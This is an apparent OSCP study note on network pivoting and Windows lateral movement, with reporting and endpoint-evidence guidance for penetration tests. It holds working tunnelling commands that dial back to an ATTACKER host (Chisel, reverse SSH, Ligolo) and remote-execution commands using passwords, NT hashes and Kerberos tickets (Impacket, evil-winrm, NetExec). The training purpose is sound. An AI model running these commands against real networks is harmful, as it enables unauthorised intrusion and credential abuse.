---
title: Pivoting and lateral movement
description: Reach newly discovered hosts while preserving identity and evidence boundaries
tags:
  - oscp
  - techniques
  - pivoting
  - lateral-movement
  - ssh
  - chisel
  - ligolo
  - proxychains
  - impacket
  - evil-winrm
  - netexec
---
 
# Pivoting and lateral movement
 
[[OSCP/07-Pivoting/README|Phase guide]] · [[OSCP/07-Pivoting/README#CLI examples and manuals|CLI examples and manuals]] · [[#Reporting a host transition|Host transition record]]
 
## Workflow
 
1. From the foothold, list interfaces, routes, local listeners, DNS behavior, and reachable internal hosts.
2. Confirm the destination is in scope and identify the service you need, not just the subnet.
3. Choose the smallest transport: local port forward for one service, SOCKS for proxy-aware TCP tools, or a routed tunnel for broader access.
4. Confirm the tunnel with one known service before scanning more broadly.
5. Re-run service enumeration through the working route and validate credentials separately on the new host.
 
## Transport choices
 
| Need                             | Method                          | Watch for                                                                                    |
|----------------------------------|---------------------------------|----------------------------------------------------------------------------------------------|
| One internal TCP service         | SSH/local forward               | The destination is reached from the SSH server, not the attacker                             |
| Several TCP tools                | SOCKS/Chisel                    | Configure proxy-aware tools; ordinary SYN and UDP scans do not traverse a normal SOCKS proxy |
| Native routes and multiple hosts | Ligolo or another routed tunnel | Interface, route, session, and conflicting VPN routes                                        |
| Callback from internal target    | Forwarded listener              | The target must be able to reach the callback address and port                               |
 
## CLI — tunneling & port forwarding
 
> **Placeholders:** `JUMP` = compromised pivot host, `ATTACKER` = your box, `TARGET`/`10.10.10.5` = internal destination.
 
### SSH forwards (when you have creds on the pivot)
```bash
ssh -L 3389:10.10.10.5:3389 user@JUMP      # local: reach ONE internal service via the pivot
ssh -D 1080 user@JUMP                        # dynamic: SOCKS proxy through the pivot
ssh -R 1080 user@ATTACKER                    # reverse SOCKS: pivot dials back to you (no inbound needed)
sshuttle -r user@JUMP 10.10.10.0/24          # VPN-like: route a whole subnet over SSH
```
 
### Chisel (no SSH; reverse SOCKS back to you)
```bash
# on ATTACKER (server)
./chisel server -p 8080 --reverse
# on the pivot (client) — reverse SOCKS
./chisel client ATTACKER:8080 R:socks
# or forward a single internal port
./chisel client ATTACKER:8080 R:3389:10.10.10.5:3389
```
 
### Ligolo-ng (routed tun — the smoothest for multi-host)
```bash
# ATTACKER: create the interface + start proxy
sudo ip tuntap add user $USER mode tun ligolo && sudo ip link set ligolo up
./proxy -selfcert
# pivot: connect the agent
./agent -connect ATTACKER:11601 -ignore-cert
# ATTACKER ligolo console: `session` to select the agent, then add the route and `start`:
sudo ip route add 10.10.10.0/24 dev ligolo
```
Now reach `10.10.10.0/24` natively — no proxychains needed.
 
### Windows-native (on a Windows pivot)
```cmd
netsh interface portproxy add v4tov4 listenport=3389 listenaddress=0.0.0.0 connectport=3389 connectaddress=10.10.10.5
plink.exe -R 1080 user@ATTACKER     REM reverse via plink if SSH client only
```
 
### Use tools through a SOCKS proxy
```bash
# /etc/proxychains4.conf -> socks5 127.0.0.1 1080
proxychains nmap -sT -Pn -n -p 139,445,3389,5985 10.10.10.5   # TCP connect only
proxychains nxc smb 10.10.10.5 -u user -p PASS
proxychains evil-winrm -i 10.10.10.5 -u user -p PASS
```
> SOCKS carries **TCP connect** only — use `-sT -Pn -n`; raw SYN scans and UDP do **not** traverse it.
 
## Lateral movement is an identity problem
 
Keep three questions separate. Did traffic reach the service? Which identity did it accept? Which operation did it authorize? A successful sign-in can still end in an access denial.
 
## CLI — lateral movement / remote execution
 
> Each tool takes a **password** (`user:PASS`), a **hash** (`-hashes :NTHASH` / `-H`), or a **ticket** (`-k -no-pass` with `KRB5CCNAME` set). Pick the quietest that works.
 
### Impacket exec family (loudest → quietest)
```bash
psexec.py  DOMAIN/user:PASS@10.10.10.5            # SYSTEM shell; drops & runs a service (noisy)
smbexec.py DOMAIN/user:PASS@10.10.10.5            # service-based, no binary dropped
wmiexec.py DOMAIN/user:PASS@10.10.10.5            # semi-interactive over WMI (stealthier)
atexec.py  DOMAIN/user:PASS@10.10.10.5 'whoami'   # scheduled task
dcomexec.py DOMAIN/user:PASS@10.10.10.5           # DCOM
# pass-the-hash / pass-the-ticket
wmiexec.py DOMAIN/user@10.10.10.5 -hashes :NTHASH
export KRB5CCNAME=ticket.ccache; psexec.py -k -no-pass DOMAIN/user@host.domain.local
```
 
### WinRM (5985/5986)
```bash
evil-winrm -i 10.10.10.5 -u user -p PASS
evil-winrm -i 10.10.10.5 -u user -H NTHASH         # pass-the-hash
```
 
### NetExec (spray → exec in one tool)
```bash
nxc smb   10.10.10.5 -u user -p PASS -x 'whoami'           # cmd via SMB
nxc smb   10.10.10.5 -u user -H NTHASH -x 'whoami'         # PtH
nxc winrm 10.10.10.5 -u user -p PASS -X '$PSVersionTable'  # PowerShell via WinRM
nxc wmi   10.10.10.5 -u user -p PASS -x 'whoami'
```
 
### RDP
```bash
xfreerdp /u:user /p:PASS /v:10.10.10.5 /dynamic-resolution
xfreerdp /u:Administrator /pth:NTHASH /v:10.10.10.5        # RDP PtH (RestrictedAdmin)
```
 
## Local CLI checks
 
### Windows session evidence
 
**Command Prompt**
 
```cmd
echo %COMPUTERNAME%   & REM Local computer name
whoami /user          & REM Current account and SID
net use               & REM Network connections in this logon session
sc.exe query Schedule & REM Local Task Scheduler status
```
 
A mapped share establishes a network connection. It does not establish remote execution rights. The Task Scheduler query above describes the local service only.
 
**PowerShell**
 
```powershell
[DateTime]::UtcNow.ToString('o')                                            # UTC timestamp
Get-SmbConnection | Select-Object ServerName, ShareName, UserName, Dialect  # Compare SMB identities with the local account
Get-PSSession | Select-Object ComputerName, State, ConfigurationName        # Sessions visible to this PowerShell process
```
 
[WinRM](https://learn.microsoft.com/en-us/windows/win32/winrm/installation-and-configuration-for-windows-remote-management) defaults to TCP 5985 for HTTP and 5986 for HTTPS. A pre-existing SMB connection is unnecessary. Compare the SMB username with the local account and record any difference. An empty session list does not rule out earlier activity.
 
### Linux session evidence
 
```bash
date -u '+%Y-%m-%dT%H:%M:%SZ'  # UTC timestamp
hostname                       # Local host name
id                             # User and group IDs
ip -brief address              # Local interface addresses
ip route show                  # Routing table
ss -lnt                        # Listening TCP sockets
```
 
Compare these results before and after cleanup. If a jump host was involved, record its name separately from the final destination. A connection to the intermediary proves only that first hop.
 
**Example.** A local listener appears in the socket listing, but the destination has no matching session evidence. Record “local listener observed” and leave destination access unconfirmed.
 
## Impacket and Windows activity
 
Impacket is a Python toolkit that implements several Windows protocols. A protocol name in a log rarely identifies the client software. Keep the observed mechanism separate from the suspected tool. Sysinternals PsExec and similarly named implementations are distinct programs.
 
| Activity under review | Corroborating evidence                               | Limit on the conclusion                                       |
|-----------------------|------------------------------------------------------|---------------------------------------------------------------|
| Windows service       | Service Control Manager records and process identity | A service event alone cannot identify PsExec or its operator. |
| Scheduled task        | Task history, configured principal and last result   | Registration alone does not prove the task ran.               |
| WMI or DCOM           | Management activity, timestamps and process records  | A management connection alone does not prove execution.       |
| WinRM                 | WinRM events and the destination logon identity      | An open management port does not establish a session.         |
 
When documenting authentication, distinguish a password, an NT hash and a Kerberos ticket. A successful logon alone does not tell you which secret the client possessed. If the method is unknown, say so. See [[OSCP/05-Windows-Escalation/05-Windows-Privilege-Escalation#Credential evidence|Windows credential evidence]].
 
## Endpoint controls and evidence
 
### Antivirus and AMSI
 
[AMSI](https://learn.microsoft.com/en-us/windows/win32/amsi/antimalware-scan-interface-portal) lets an application submit content to an antimalware provider for inspection. Record the application, provider, time, detection and action separately. A missing alert does not show that the content was inspected or that a control was bypassed.
 
### Application control
 
A signed program such as MSBuild can have legitimate uses. Review its caller, the project involved and the applicable policy before classifying the activity. A signature identifies the publisher of the executable. It does not establish approval for the work the executable performed.
 
| Log channel                 | Audit only | Enforced block |
|-----------------------------|------------|----------------|
| AppLocker / EXE and DLL     | 8003       | 8004           |
| CodeIntegrity / Operational | 3076       | 3077           |
 
**Example.** AppLocker event 8003 means that rule would have blocked the file under enforcement. Report the audit decision. Confirm the process outcome separately because another control may have intervened.
 
Check the event ID against the correct channel in Microsoft's [AppLocker event guide](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker) and [App Control event guide](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/operations/event-id-explanations).
 
### Local event review
 
Use PowerShell on the machine whose logs you are reviewing. The query samples up to ten events per channel from the last hour.
 
```powershell
$since = (Get-Date).AddHours(-1)  # Start of the review window
$logs = 'Microsoft-Windows-Windows Defender/Operational', 'Microsoft-Windows-AppLocker/EXE and DLL', 'Microsoft-Windows-CodeIntegrity/Operational'  # Local event channels
foreach ($log in $logs) { Get-WinEvent -FilterHashtable @{LogName=$log; StartTime=$since} -MaxEvents 10 | Select-Object TimeCreated, LogName, Id, LevelDisplayName, Message }  # Latest 10 events per channel
```
 
Record the time zone, channel and event ID. Note unavailable channels and permission errors. A busy channel may contain more matching events than the sample shows.
 
## Reporting a host transition
 
Use one row per transition. Record the date and time in UTC. Include the authentication method only when known. Keep passwords, hashes and tickets out of the report.
 
### Worked finding — read access outside the approved group
 
| UTC              | Source            | Destination | Accepted identity | Observed result      |
|------------------|-------------------|-------------|-------------------|----------------------|
| 2026-01-15 14:05 | LAB01, local user | FILE01, SMB | `LAB\reader`      | Read test file, E-03 |
 
- **Impact.** A user outside the finance team could read a synthetic test file in the restricted folder. The test did not establish write access or administrative control.
- **Cause.** The folder inherited read permission from a broader staff group. Evidence E-04 shows the inherited entry and affected membership.
- **Recommendation.** Have the folder owner restrict access to the approved finance group and review sibling folders with the same inheritance.
- **Retest.** Confirm that the original account is denied and that an approved finance account can still read the test file.
 
### Report handoff
 
Follow the [[OSCP/08-Evidence-and-Reporting/README#Report structure|report structure]]. Put the business impact in the executive summary, scope and limitations in the introduction, and findings in descending severity. Keep the verification procedure in the methodology and lengthy output in the appendices.
 
Annotate E-03 and E-04 with the account, resource and result. Check the exported report for selectable secrets and hidden layers. Use labels alongside color so the evidence remains readable in grayscale. See [[OSCP/08-Evidence-and-Reporting/README#Screenshots and redaction|screenshot redaction]], the [[OSCP/08-Evidence-and-Reporting/Writeup-Templates/Findings-Template|finding template]] and [public report samples](https://github.com/juliocesarfort/public-pentesting-reports).
 
## HTB examples
 
- [[Writeups/HTB-Machines/Pirate-Writeup|Pirate]]: Ligolo exposed `192.168.100.0/24`, then PetitPotam/NTLM relay and delegation moved the chain from WEB01 to DC01.
- [[Writeups/HTB-Machines/NanoCorp-Writeup|NanoCorp]]: an ACL transition produced a service-account credential, then Kerberos and WinRM over TLS validated the next host access.
- [[Writeups/HTB-Machines/Checkpoint-Writeup|Checkpoint]]: a recovered key was tested against the `VMBackups` SMB share before memory forensics produced the next credential.
 
Use [[OSCP/Reference/Pivoting|pivoting reference]] for tunnel syntax, [[OSCP/Reference/Lateral-Movement|lateral movement and remote execution]] for running code on the new host (PsExec, WinRM, Impacket, pass-the-hash), and [[OSCP/06-Active-Directory/README|AD phase]] for identity tracking.
 
